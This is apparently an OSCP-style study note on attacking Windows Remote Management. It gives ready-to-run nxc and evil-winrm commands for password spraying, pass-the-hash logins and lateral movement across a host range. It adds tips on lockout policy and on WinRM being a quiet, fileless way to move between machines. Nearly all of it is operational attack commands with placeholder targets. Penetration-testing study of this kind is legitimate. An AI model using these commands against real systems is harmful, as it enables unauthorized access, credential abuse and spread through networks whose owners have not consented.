# WinRM Attacks

## Overview

| # | Attack | Needs | Result |
|---|--------|-------|--------|
| 1 | Password spraying | user list | valid creds |
| 2 | Pass the Hash | NTLM hash | shell |
| 3 | Lateral movement | admin creds or hash | shell on another host |

## 1. Password spraying

```shell
nxc winrm <ip> -u <user.list> -p '<password>' --continue-on-success
```

> Check the lockout policy first. WinRM logs every failed attempt.

## 2. Pass the Hash

```shell
evil-winrm -i <ip> -u <user> -H <nthash>
nxc winrm <ip> -u <user> -H <nthash>
```

## 3. Lateral movement

```shell
nxc winrm <range> -u <user> -p '<password>' --continue-on-success
```

> WinRM is often the quietest way to move between Windows hosts: no service creation, no file on disk.

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/5985,5986 WinRM/WinRM|WinRM]] — main note
- [[OSCP/TTP/🧩 Pre-exploitation/Password Attacks/Index|Index]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash|Pass the Hash]]
